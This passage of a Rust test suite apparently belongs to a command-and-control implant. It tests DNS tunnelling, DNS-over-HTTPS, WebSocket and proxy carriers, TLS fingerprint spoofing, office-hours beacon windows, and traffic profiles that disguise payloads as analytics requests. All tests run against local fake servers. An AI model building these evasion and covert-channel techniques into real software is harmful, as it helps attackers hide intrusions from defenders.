            {"url": "http://127.0.0.1:8080/", "transport": "http", "priority": 4}
        ]
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    let eps = cfg.endpoint_states();
    let summary: Vec<(String, String)> = eps.into_iter().map(|e| (e.transport, e.url)).collect();
    assert_eq!(
        summary,
        vec![
            ("ws".to_string(), "wss://host/ws".to_string()),
            ("tcp".to_string(), "tcp://127.0.0.1:7447".to_string()),
            ("doh".to_string(), "dohs://resolver/dns-query".to_string()),
            ("http".to_string(), "http://127.0.0.1:8080".to_string()),
            ("dns".to_string(), "dns://127.0.0.1:5353/t.test".to_string()),
        ]
    );
    assert_eq!(cfg.http_endpoints(), vec!["http://127.0.0.1:8080".to_string()]);
}

#[test]
fn tls_fingerprint_validation_and_config() {
    let valid = serde_json::json!({
        "alpn": ["http/1.1"], "min_version": "1.2", "max_version": "1.3",
        "cipher_suites": ["TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256"],
        "curves": ["X25519", "P-256"], "server_name": "sni.example", "disable_session_tickets": true
    });
    let cfg = crate::tls::TlsFingerprintConfig::parse_option(&Some(valid)).unwrap().unwrap();
    assert_eq!(cfg.effective_server_name("fallback"), "sni.example");
    let built = crate::tls::build_client_config(Some(&cfg), &[]).unwrap();
    assert_eq!(built.alpn_protocols, vec![b"http/1.1".to_vec()]);
    assert_eq!(built.crypto_provider().cipher_suites.len(), 1);

    for bad in [
        serde_json::json!({"bogus": 1}),
        serde_json::json!({"min_version": "1.0"}),
        serde_json::json!({"cipher_suites": ["NOT_A_CIPHER"]}),
        serde_json::json!({"curves": ["P-521"]}),
        serde_json::json!({"alpn": ["a", "a"]}),
    ] {
        assert!(crate::tls::TlsFingerprintConfig::parse_option(&Some(bad)).is_err());
    }
    assert!(crate::tls::TlsFingerprintConfig::parse_option(&None).unwrap().is_none());
}

#[test]
fn proxy_url_validation_and_split() {
    assert!(crate::proxy::ProxyConfig::parse("http://user:pass@127.0.0.1:8080").is_ok());
    assert!(crate::proxy::ProxyConfig::parse("socks5h://127.0.0.1:1080").is_ok());
    assert!(crate::proxy::ProxyConfig::parse("socks4://127.0.0.1:1080").is_err());
    assert!(crate::proxy::ProxyConfig::parse("http://127.0.0.1").is_err());
    assert_eq!(crate::proxy::split_host_port("127.0.0.1:8080").unwrap(), ("127.0.0.1".into(), 8080));
    assert_eq!(crate::proxy::split_host_port("[::1]:443").unwrap(), ("::1".into(), 443));
    assert!(crate::proxy::split_host_port("nope").is_err());
}

#[test]
fn heartbeat_window_parse_active_and_next_start() {
    use chrono::{Datelike, TimeZone, Timelike, Utc};
    let w = crate::hbpolicy::parse_window("  Mon-Fri  09:00-19:00  Asia/Shanghai ").unwrap().unwrap();
    assert_eq!(w.as_str(), "Mon-Fri 09:00-19:00 Asia/Shanghai");
    let local = |y, mo, d, h, mi| chrono_tz::Asia::Shanghai.with_ymd_and_hms(y, mo, d, h, mi, 0).unwrap().with_timezone(&Utc);
    assert!(w.active(local(2026, 12, 30, 9, 0))); // Wednesday
    assert!(w.active(local(2026, 12, 30, 18, 59)));
    assert!(!w.active(local(2026, 12, 30, 19, 0)));
    assert!(!w.active(local(2026, 12, 27, 10, 0))); // Sunday
    // Monday 2026-01-05 09:30 local; previous Friday evening.
    let fri = local(2026, 1, 2, 20, 0);
    let next = w.next_start(fri).with_timezone(&chrono_tz::Asia::Shanghai);
    assert_eq!((next.day(), next.hour(), next.minute()), (5, 9, 0));
    assert_eq!(w.off_window_gap(fri), (w.next_start(fri) - fri).to_std().unwrap());

    let always = crate::hbpolicy::parse_window("* 00:00-24:00 UTC").unwrap().unwrap();
    let utc = Utc.with_ymd_and_hms(2026, 1, 1, 12, 0, 0).unwrap();
    assert!(always.active(utc));
    assert_eq!(always.off_window_gap(utc), std::time::Duration::ZERO);
    assert!(crate::hbpolicy::parse_window("").unwrap().is_none());
    for bad in ["Mon 09:00-10:00 No/Such_Zone", "Fri-Mon 09:00-10:00 UTC", "Mon 19:00-08:00 UTC", "Mon 09:00"] {
        assert!(crate::hbpolicy::parse_window(bad).is_err(), "bad spec accepted: {bad}");
    }
}

#[test]
fn task_start_limiter_and_telemetry_frame() {
    use std::time::{Duration, Instant};
    let mut lim = crate::ratelimit::TaskStartLimiter::new();
    lim.set(60); // 1 per second, burst 1
    let t0 = Instant::now();
    assert!(lim.allow(t0).0);
    let (ok, wait) = lim.allow(t0);
    assert!(!ok);
    assert!(wait >= Duration::from_millis(900) && wait <= Duration::from_millis(1100), "wait={wait:?}");
    assert!(lim.allow(t0 + Duration::from_secs(1)).0);
    let mut unlimited = crate::ratelimit::TaskStartLimiter::new();
    assert!(unlimited.allow(t0).0 && unlimited.allow(t0).0);
    let _ = (Duration::ZERO,);
    let snap = crate::telemetry::TelemetrySnapshot {
        uptime_sec: 5, sleep_sec: 1, jitter_pct: 10, key_epoch: 2, poll_count: 3,
        tasks_completed: 4, tasks_failed: 1, tasks_running: 1, tasks_queued: 0,
        blob_pending: false, pivots_active: 0, traffic_blob_kbps: None,
        traffic_tasks_per_min: Some(30), interactive_boost: true,
        bof_jobs: Vec::new(),
    };
    let frame = crate::telemetry::build_telemetry_frame(&snap).unwrap();
    let h = frame.header.unwrap();
    assert_eq!(h.r#type, pb::FrameType::Telemetry as i32);
    assert_ne!(h.priority, pb::FramePriority::Unspecified as i32);
    let v: serde_json::Value = serde_json::from_slice(&frame.payload).unwrap();
    assert_eq!(v["poll_count"], 3);
    assert_eq!(v["traffic_tasks_per_min"], 30);
    assert!(v.get("traffic_blob_kbps").is_none());
    assert_eq!(v["interactive_boost"], true);
    let mut with_jobs = snap.clone();
    with_jobs.bof_jobs = vec![serde_json::json!({
        "job_id": "bofjob-0123456789abcdef", "state": "COMPLETED", "output_bytes": 12
    })];
    let frame = crate::telemetry::build_telemetry_frame(&with_jobs).unwrap();
    let v: serde_json::Value = serde_json::from_slice(&frame.payload).unwrap();
    assert_eq!(v["bof_jobs"][0]["job_id"], "bofjob-0123456789abcdef");
    assert_eq!(v["bof_jobs"][0]["state"], "COMPLETED");
    assert_eq!(v["bof_jobs"][0]["output_bytes"], 12);
}

#[tokio::test]
async fn ws_client_against_fake_gateway() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut req = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            req.push(b[0]);
            if req.len() >= 4 && &req[req.len() - 4..] == b"\r\n\r\n" {
                break;
            }
        }
        let text = String::from_utf8_lossy(&req);
        let key = text
            .lines()
            .find_map(|l| l.split_once(':').filter(|(k, _)| k.eq_ignore_ascii_case("sec-websocket-key")).map(|(_, v)| v.trim().to_string()))
            .unwrap();
        let accept = crate::ws::ws_accept(&key);
        let resp = format!("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: {accept}\r\n\r\n");
        sock.write_all(resp.as_bytes()).await.unwrap();
        // Read one masked binary frame.
        let mut hdr = [0u8; 2];
        sock.read_exact(&mut hdr).await.unwrap();
        assert_eq!(hdr[0] & 0x0f, 2);
        let n = (hdr[1] & 0x7f) as usize;
        assert_ne!(hdr[1] & 0x80, 0);
        let mut mask = [0u8; 4];
        sock.read_exact(&mut mask).await.unwrap();
        let mut payload = vec![0u8; n];
        sock.read_exact(&mut payload).await.unwrap();
        for (i, b) in payload.iter_mut().enumerate() {
            *b ^= mask[i % 4];
        }
        assert_eq!(payload[0], 2);
        // Ping then reply binary frame.
        sock.write_all(&[0x89, 2, b'h', b'i']).await.unwrap();
        let mut pong = [0u8; 8];
        sock.read_exact(&mut pong).await.unwrap();
        assert_eq!(pong[0] & 0x0f, 0xa);
        let mut reply = vec![0u8; 1 + 8];
        reply[0] = 0;
        reply[1..].copy_from_slice(b"ws-reply");
        let mut frame = vec![0x82, reply.len() as u8];
        frame.extend_from_slice(&reply);
        sock.write_all(&frame).await.unwrap();
    });
    let mut client = crate::ws::WsClient::connect(&format!("ws://{addr}/v1/ws"), &[], None, None)
        .await
        .expect("ws connect");
    let out = client.exchange_raw(&[2, 0, 1, b'x', b'y']).await.unwrap();
    let (body, status, _) = crate::ws::decode_gateway_reply(&out);
    assert_eq!(status, 200);
    assert_eq!(body, b"ws-reply");
    srv.await.unwrap();
}

#[tokio::test]
async fn tcp_carrier_round_trip() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut hdr = [0u8; 4];
        sock.read_exact(&mut hdr).await.unwrap();
        let n = u32::from_be_bytes(hdr) as usize;
        let mut frame = vec![0u8; n];
        sock.read_exact(&mut frame).await.unwrap();
        assert_eq!(frame[0], 2); // poll action frame with transport id
        let target = &frame[1..];
        let tlen = u16::from_be_bytes([target[0], target[1]]) as usize;
        assert_eq!(&target[2..2 + tlen], b"tid-1");
        let reply = [&[0u8][..], b"tcp-reply"].concat();
        sock.write_all(&(reply.len() as u32).to_be_bytes()).await.unwrap();
        sock.write_all(&reply).await.unwrap();
    });
    let http = reqwest::Client::new();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("tcp://{addr}"),
        transport: "tcp".into(),
        priority: 0,
    };
    let (body, status) = carrier
        .post(&http, &ep, "/v1/poll", b"poll-body".to_vec(), Some("tid-1"), None)
        .await
        .expect("tcp carrier");
    assert_eq!(status, 200);
    assert_eq!(body, b"tcp-reply");
    srv.await.unwrap();
}

#[tokio::test]
async fn dns_carrier_udp_multi_chunk_reply_and_fetch() {
    use std::collections::HashMap;
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let reply_body = vec![b'R'; 600];
    let expected = reply_body.clone();
    let udp = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let port = udp.local_addr().unwrap().port();
    let state: Arc<Mutex<(HashMap<u16, Vec<Vec<u8>>>, HashMap<u16, Vec<Vec<u8>>>)>> =
        Arc::new(Mutex::new((HashMap::new(), HashMap::new())));
    let st = state.clone();
    tokio::spawn(async move {
        let mut buf = vec![0u8; 4096];
        loop {
            let Ok((n, peer)) = udp.recv_from(&mut buf).await else { break };
            let query = &buf[..n];
            let Ok(q) = crate::dnstunnel::decode_query(query) else { continue };
            let resp = if q.fetch {
                let guard = st.lock().unwrap();
                let chunks = guard.1.get(&q.mid).cloned().unwrap_or_default();
                let chunk = chunks.get(q.seq as usize).cloned().unwrap_or_default();
                crate::dnstunnel::encode_response(query, q.mid, chunks.len() as u16, q.seq, 0, &chunk, 0).unwrap()
            } else {
                let mut guard = st.lock().unwrap();
                let entry = guard.0.entry(q.mid).or_default();
                while entry.len() <= q.seq as usize {
                    entry.push(Vec::new());
                }
                entry[q.seq as usize] = q.chunk.clone();
                if (q.seq as usize) + 1 < q.total as usize {
                    crate::dnstunnel::encode_response(query, q.mid, 0, 0, 0, &[], 0).unwrap()
                } else {
                    let full: Vec<u8> = entry.concat();
                    let mut payload = vec![0u8]; // gateway status OK
                    payload.extend_from_slice(&reply_body);
                    let chunks = crate::dnstunnel::split_chunks(&payload, crate::dnstunnel::MAX_REPLY_CHUNK_BYTES);
                    let total = chunks.len() as u16;
                    let first = chunks[0].clone();
                    guard.1.insert(q.mid, chunks);
                    // correct action frame length handling by client expects assembled full frame
                    let _ = &full;
                    crate::dnstunnel::encode_response(query, q.mid, total, 0, 0, &first, 0).unwrap()
                }
            };
            let _ = udp.send_to(&resp, peer).await;
        }
    });
    let _ = tokio::net::TcpListener::bind(format!("127.0.0.1:{port}")).await;
    let http = reqwest::Client::new();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("dns://127.0.0.1:{port}/t.example.test"),
        transport: "dns".into(),
        priority: 0,
    };
    let body = vec![b'Q'; 200]; // needs multiple query chunks (>105 bytes)
    let (out, status) = carrier
        .post(&http, &ep, "/v1/poll", body, Some("tid-dns"), None)
        .await
        .expect("dns carrier");
    assert_eq!(status, 200);
    assert_eq!(out, expected);
}

#[tokio::test]
async fn http_connect_and_socks5_proxy_dialers() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    // Echo target.
    let target_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let target_addr = target_listener.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = target_listener.accept().await else { break };
            tokio::spawn(async move {
                let mut buf = [0u8; 256];
                loop {
                    let Ok(n) = s.read(&mut buf).await else { break };
                    if n == 0 { break; }
                    if s.write_all(&buf[..n]).await.is_err() { break; }
                }
            });
        }
    });

    // HTTP CONNECT proxy requiring Basic user:pass.
    let http_proxy = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let http_proxy_addr = http_proxy.local_addr().unwrap();
    tokio::spawn(async move {
        let (mut sock, _) = http_proxy.accept().await.unwrap();
        let mut head = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            head.push(b[0]);
            if head.len() >= 4 && &head[head.len() - 4..] == b"\r\n\r\n" { break; }
        }
        let text = String::from_utf8_lossy(&head).to_string();
        assert!(text.starts_with(&format!("CONNECT {target_addr} HTTP/1.1")));
        let want_auth = format!("Basic {}", base64::engine::general_purpose::STANDARD.encode("user:pass"));
        assert!(text.to_ascii_lowercase().contains(&format!("proxy-authorization: {}", want_auth.to_ascii_lowercase())));
        let mut dst = tokio::net::TcpStream::connect(target_addr).await.unwrap();
        sock.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n").await.unwrap();
        let _ = tokio::io::copy_bidirectional(&mut sock, &mut dst).await;
    });
    let proxy = crate::proxy::ProxyConfig::parse(&format!("http://user:pass@{http_proxy_addr}")).unwrap();
    let mut stream = crate::proxy::dial_stream(&target_addr.to_string(), false, None, Some(&proxy)).await.unwrap();
    stream.write_all(b"http-proxy-echo").await.unwrap();
    let mut buf = [0u8; 15];
    stream.read_exact(&mut buf).await.unwrap();
    assert_eq!(&buf, b"http-proxy-echo");

    // SOCKS5 proxy with username/password auth and domain/IP target.
    let socks_proxy = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let socks_proxy_addr = socks_proxy.local_addr().unwrap();
    tokio::spawn(async move {
        let (mut sock, _) = socks_proxy.accept().await.unwrap();
        let mut greet = [0u8; 2];
        sock.read_exact(&mut greet).await.unwrap();
        assert_eq!(greet[0], 5);
        let mut methods = vec![0u8; greet[1] as usize];
        sock.read_exact(&mut methods).await.unwrap();
        assert!(methods.contains(&2));
        sock.write_all(&[5, 2]).await.unwrap();
        let mut ah = [0u8; 2];
        sock.read_exact(&mut ah).await.unwrap();
        let mut u = vec![0u8; ah[1] as usize];
        sock.read_exact(&mut u).await.unwrap();
        let mut pl = [0u8; 1];
        sock.read_exact(&mut pl).await.unwrap();
        let mut p = vec![0u8; pl[0] as usize];
        sock.read_exact(&mut p).await.unwrap();
        assert_eq!((u.as_slice(), p.as_slice()), (b"suser".as_slice(), b"spass".as_slice()));
        sock.write_all(&[1, 0]).await.unwrap();
        let mut req = [0u8; 4];
        sock.read_exact(&mut req).await.unwrap();
        assert_eq!((req[0], req[1], req[3]), (5, 1, 1));
        let mut ip = [0u8; 4];
        sock.read_exact(&mut ip).await.unwrap();
        let mut port = [0u8; 2];
        sock.read_exact(&mut port).await.unwrap();
        let taddr = std::net::SocketAddr::from((ip, u16::from_be_bytes(port)));
        assert_eq!(taddr, target_addr);
        let mut dst = tokio::net::TcpStream::connect(taddr).await.unwrap();
        sock.write_all(&[5, 0, 0, 1, 127, 0, 0, 1, 0, 0]).await.unwrap();
        let _ = tokio::io::copy_bidirectional(&mut sock, &mut dst).await;
    });
    let sproxy = crate::proxy::ProxyConfig::parse(&format!("socks5h://suser:spass@{socks_proxy_addr}")).unwrap();
    let mut sstream = crate::proxy::dial_stream(&target_addr.to_string(), false, None, Some(&sproxy)).await.unwrap();
    sstream.write_all(b"socks5-echo").await.unwrap();
    let mut sbuf = [0u8; 11];
    sstream.read_exact(&mut sbuf).await.unwrap();
    assert_eq!(&sbuf, b"socks5-echo");
}

#[tokio::test]
async fn doh_carrier_against_fake_rfc8484_server() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut head = Vec::new();
        let mut b = [0u8; 1];
        loop {
            sock.read_exact(&mut b).await.unwrap();
            head.push(b[0]);
            if head.len() >= 4 && &head[head.len() - 4..] == b"\r\n\r\n" { break; }
        }
        let text = String::from_utf8_lossy(&head).to_string();
        assert!(text.starts_with("POST /dns-query HTTP/1.1"));
        assert!(text.to_ascii_lowercase().contains("content-type: application/dns-message"));
        let cl = text
            .lines()
            .find_map(|l| l.split_once(':').filter(|(k, _)| k.eq_ignore_ascii_case("content-length")).map(|(_, v)| v.trim().parse::<usize>().unwrap()))
            .unwrap();
        let mut body = vec![0u8; cl];
        sock.read_exact(&mut body).await.unwrap();
        let (id, frame) = crate::dohwire::decode_query(&body).unwrap();
        assert_eq!(frame[0], 2); // poll action frame
        let tlen = u16::from_be_bytes([frame[1], frame[2]]) as usize;
        assert_eq!(&frame[3..3 + tlen], b"tid-doh");
        let mut reply = vec![0u8];
        reply.extend_from_slice(b"doh-reply");
        let resp_body = crate::dohwire::encode_response(id, &reply).unwrap();
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/dns-message\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            resp_body.len()
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
        sock.write_all(&resp_body).await.unwrap();
    });
    let http = reqwest::Client::builder().danger_accept_invalid_certs(true).build().unwrap();
    let mut carrier = crate::carrier::CarrierState::new(None, None);
    let ep = crate::config::EndpointState {
        url: format!("doh+http://{addr}/dns-query"),
        transport: "doh".into(),
        priority: 0,
    };
    let (out, status) = carrier.post(&http, &ep, "/v1/poll", b"poll".to_vec(), Some("tid-doh"), None).await.expect("doh carrier");
    assert_eq!(status, 200);
    assert_eq!(out, b"doh-reply");
    srv.await.unwrap();
}

#[test]
fn client_builds_with_tls_fingerprint_and_socks_proxy() {
    let raw = serde_json::json!({
        "listener_id": "l-1", "implant_uuid": "imp-1", "key_id": "k1",
        "server_url": "http://127.0.0.1:8080",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "sleep_sec": 1, "jitter_pct": 10,
        "proxy_url": "socks5h://user:pass@127.0.0.1:1080",
        "tls_fingerprint": {"alpn": ["http/1.1"], "min_version": "1.2", "server_name": "sni.example"}
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    let client = crate::client::Client::new(cfg).expect("client with proxy and fingerprint");
    assert_eq!(client.sleep_sec, 1);
    let mut cfg_edge = ImplantConfig {
        listener_id: "l".into(), implant_uuid: "i".into(), key_id: "k".into(),
        server_url: "http://127.0.0.1:8080".into(),
        private_key: b64(&[1u8; 32]), server_public_key: b64(&[2u8; 32]),
        ..Default::default()
    };
    cfg_edge.edge = Some(crate::config::EdgeClientConfig { gate_key: b64(&[3u8; 32]), profiles: vec![] });
    assert!(crate::client::Client::new(cfg_edge).is_err());
}

fn shaping_test_profile() -> crate::shaping::Profile {
    crate::shaping::parse_profile(
        br#"{"hosts":["127.0.0.1","metrics.cdn-edge-example.com"],"methods":["POST"],"paths":["/v2/ingest/events"],"gate":{"token_in":"header","token_header":"X-Request-Trace","token_prefix":"tr-","window_sec":120},"upstream":{"extra_fields":{"app":"desktop-sync"}},"downstream":{"extra_fields":{"ok":true}},"chaff":{"min_bytes":8,"max_bytes":24,"alphabet":"alnum_lower"}}"#,
    )
    .expect("profile")
}

#[test]
fn shaping_profile_gate_token_and_round_trip() {
    let mut p = shaping_test_profile();
    assert_eq!(p.gate.skew_slices, 1);
    assert_eq!(p.upstream.payload_field, "meta");
    assert_eq!(p.downstream.payload_field, "cursor");
    let key = vec![0x33u8; 32];
    let listener = "01LISTENER";
    let secret = b"opaque L2 ciphertext bytes \x00\xff";
    let now_secs = 1_800_000_000i64;
    let req = crate::shaping::encode_request(&p, &key, listener, 2, secret, now_secs * 1000).unwrap();
    assert_eq!((req.method.as_str(), req.path.as_str(), req.host.as_str()), ("POST", "/v2/ingest/events", "127.0.0.1"));
    let token = req.header.get("X-Request-Trace").expect("gate token header");
    assert!(token.starts_with("tr-") && token.len() == 3 + 48);
    assert!(!req.body.windows(secret.len()).any(|w| w == secret));
    let fields: serde_json::Value = serde_json::from_slice(&req.body).unwrap();
    assert_eq!(fields["app"], "desktop-sync");
    assert!(fields.get("ts").is_some());
    let pad = fields["pad"].as_str().unwrap();
    assert!(pad.len() >= 8 && pad.len() <= 24);
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 2, token, now_secs).is_some());
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 2, token, now_secs + 120).is_some());
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 2, token, now_secs + 600).is_none());
    assert!(crate::shaping::verify_gate_token(&p, &key, listener, 3, token, now_secs).is_none());
    assert!(crate::shaping::verify_gate_token(&p, &[0x44u8; 32], listener, 2, token, now_secs).is_none());
    assert_eq!(crate::shaping::decode_request_payload(&p, &req.body).unwrap(), secret);
    let (status, headers, resp_body) = crate::shaping::encode_response(&p, secret, now_secs).unwrap();
    assert_eq!(status, 200);
    assert_eq!(headers.get("Content-Type").map(String::as_str), Some("application/json; charset=utf-8"));
    assert!(!resp_body.windows(secret.len()).any(|w| w == secret));
    assert_eq!(crate::shaping::decode_response_payload(&p, &resp_body).unwrap(), secret);

    // Query token placement.
    p.gate.token_in = "query".into();
    p.gate.token_param = "trace".into();
    p.methods.push("GET".into());
    p.normalize().unwrap();
    let qreq = crate::shaping::encode_request(&p, &key, "listener", 1, b"cipher", now_secs * 1000).unwrap();
    assert!(qreq.query.starts_with("trace=") && !qreq.header.contains_key("X-Request-Trace"));
    let token = qreq.query.split('=').nth(1).unwrap();
    let decoded_token: String = url::form_urlencoded::parse(qreq.query.as_bytes()).map(|(_, v)| v.to_string()).next().unwrap();
    assert!(crate::shaping::verify_gate_token(&p, &key, "listener", 1, &decoded_token, now_secs).is_some());
    assert!(token.starts_with("tr-"));
    assert!(p.host_allowed("127.0.0.1:9443"));
    assert!(p.host_allowed("METRICS.CDN-EDGE-EXAMPLE.COM."));
    assert!(!p.host_allowed("evil.example"));
}

#[test]
fn shaping_transforms_encodings_placements_and_validation() {
    let key = vec![0x11u8; 32];
    let secret = [b"opaque noise payload \x00\xff".as_slice(), &vec![b'x'; 200]].concat();
    let raw = serde_json::json!({
        "hosts": ["edge.example"], "methods": ["POST"], "paths": ["/sync"],
        "gate": {"token_in":"header","token_header":"X-Trace","token_prefix":"tr-","window_sec":120},
        "upstream": {
            "encoding":"hex",
            "transforms":[
                {"type":"gzip"},
                {"type":"xor","key":"a1b2c3"},
                {"type":"xchacha20","key":hex::encode(&key)}
            ],
            "extra_fields":{"app":"agent"}
        },
        "downstream": {
            "encoding":"base64_std",
            "transforms":[{"type":"gzip"},{"type":"xchacha20","key":hex::encode(&key)}]
        },
        "chaff":{"min_bytes":4,"max_bytes":12,"alphabet":"hex_lower"}
    });
    let mut p: crate::shaping::Profile = serde_json::from_value(raw).unwrap();
    p.normalize().unwrap();
    let now = 1_800_000_000i64 * 1000;
    let req = crate::shaping::encode_request(&p, &key, "listener", 3, &secret, now).unwrap();
    assert!(!req.body.windows(secret.len()).any(|w| w == secret));
    let fields: serde_json::Value = serde_json::from_slice(&req.body).unwrap();
    assert!(fields.get("app").is_some());
    assert_eq!(crate::shaping::decode_request_payload(&p, &req.body).unwrap(), secret);
    // Tamper the xchacha20 shell: authenticated decrypt must fail.
    let mut tampered = fields.clone();
    let meta = tampered["meta"].as_str().unwrap().to_string();
    let repl = if meta.starts_with('0') { '1' } else { '0' };
    tampered["meta"] = serde_json::Value::String(format!("{repl}{}", &meta[1..]));
    let tampered_body = serde_json::to_vec(&tampered).unwrap();
    assert!(crate::shaping::decode_request_payload(&p, &tampered_body).is_err());
    let (status, headers, resp_body) = crate::shaping::encode_response(&p, &secret, 1_800_000_000).unwrap();
    assert_eq!(status, 200);
    assert_eq!(headers.get("Content-Type").map(String::as_str), Some("application/json; charset=utf-8"));
    assert_eq!(crate::shaping::decode_response_payload(&p, &resp_body).unwrap(), secret);

    // Form/template/raw placements.
    for (placement, template, encoding) in [
        ("form", "", "base64_std"),
        ("template", "user=agent&data={{payload}}&t={{ts}}&pad={{chaff}}&src={{extra:app}}", "base64url_nopad"),
        ("raw", "", "hex"),
    ] {
        let spec = serde_json::json!({
            "hosts":["h"],"methods":["POST"],"paths":["/p"],
            "gate":{"token_in":"header","token_header":"X-T","token_prefix":"tr-","window_sec":120},
            "upstream":{"placement":placement,"template":template,"encoding":encoding,
                        "extra_fields": if template.is_empty() { serde_json::json!({"app":"sync","v":2}) } else { serde_json::json!({"app":"agent"}) }},
            "downstream":{"placement":placement,"template":template,"encoding":encoding,
                          "extra_fields": if template.is_empty() { serde_json::json!({"ok":true}) } else { serde_json::json!({"app":"agent"}) }},
            "chaff":{"min_bytes":2,"max_bytes":6}
        });
        let mut p: crate::shaping::Profile = serde_json::from_value(spec).unwrap();
        p.normalize().unwrap();
        let req = crate::shaping::encode_request(&p, &[0x22u8; 32], "l", 1, b"payload bytes", now).unwrap();
        assert_eq!(crate::shaping::decode_request_payload(&p, &req.body).unwrap(), b"payload bytes");
        let (_, _, resp) = crate::shaping::encode_response(&p, b"payload bytes", 1_800_000_000).unwrap();
        assert_eq!(crate::shaping::decode_response_payload(&p, &resp).unwrap(), b"payload bytes");
        if placement == "form" {
            assert_eq!(p.upstream.content_type, "application/x-www-form-urlencoded");
            let body = String::from_utf8_lossy(&req.body);
            assert!(body.contains("meta=") && body.contains("pad=") && body.contains("ts=") && body.contains("v=2"));
        } else if placement == "template" {
            assert_eq!(p.upstream.content_type, "text/plain; charset=utf-8");
            assert!(String::from_utf8_lossy(&req.body).starts_with("user=agent&data="));
        } else {
            assert_eq!(p.upstream.content_type, "application/octet-stream");
            assert!(hex::decode(String::from_utf8_lossy(&req.body).trim()).is_ok());
        }
    }
    for bad in [
        r#"{"hosts":[]}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["no-slash"]}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"gate":{"window_sec":5}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"upstream":{"payload_field":"a","chaff_field":"a"}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"upstream":{"encoding":"rot13"}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"downstream":{"status_code":500}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"chaff":{"min_bytes":100,"max_bytes":10}}"#,
        r#"{"hosts":["h"],"methods":["POST"],"paths":["/x"],"upstream":{"placement":"template","template":"a={{payload}}&x={{extra:missing}}"}}"#,
    ] {
        assert!(crate::shaping::parse_profile(bad.as_bytes()).is_err(), "invalid profile accepted: {bad}");
    }
}

#[test]
fn config_edge_and_beacon_profiles_validate_and_normalize() {
    let profile = serde_json::json!({
        "hosts":["edge.example"],"methods":["POST","GET"],"paths":["/sync"]
    });
    let edge_cfg = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"https://edge.example",
        "edge":{"gate_key": b64(&[9u8; 32]), "profiles":[{"version":2,"spec":profile}]},
        "endpoints":[{"url":"https://edge.example/","transport":"edge","priority":0}]
    });
    let edge: ImplantConfig = serde_json::from_value(edge_cfg).unwrap();
    let client = crate::client::Client::new(edge).expect("edge client");
    assert_eq!(client.profile_version, 2);
    let beacon_cfg = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"ws://127.0.0.1:8080",
        "beacon_shaping":{"gate_key": b64(&[9u8; 32]), "version":0, "spec":{"hosts":["c.example"],"methods":["GET"],"paths":["/x"]}}
    });
    let beacon: ImplantConfig = serde_json::from_value(beacon_cfg).unwrap();
    let client = crate::client::Client::new(beacon).expect("beacon client");
    assert_eq!(client.profile_version, 1);
    // Both edge and beacon set is rejected.
    let both = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"http://127.0.0.1:8080",
        "edge":{"gate_key": b64(&[9u8; 32]), "profiles":[{"version":1,"spec":profile}]},
        "beacon_shaping":{"gate_key": b64(&[9u8; 32]), "spec":profile}
    });
    let cfg: ImplantConfig = serde_json::from_value(both).unwrap();
    assert!(crate::client::Client::new(cfg).is_err());
}

#[test]
fn shaping_canary_rollout_state_machine() {
    let base_spec = serde_json::json!({"hosts":["c.example"],"methods":["POST"],"paths":["/v1"]});
    let cfg_json = serde_json::json!({
        "listener_id":"l-1","implant_uuid":"imp-1","key_id":"k1",
        "private_key": b64(&[1u8; 32]), "server_public_key": b64(&[2u8; 32]),
        "server_url":"http://127.0.0.1:8080",
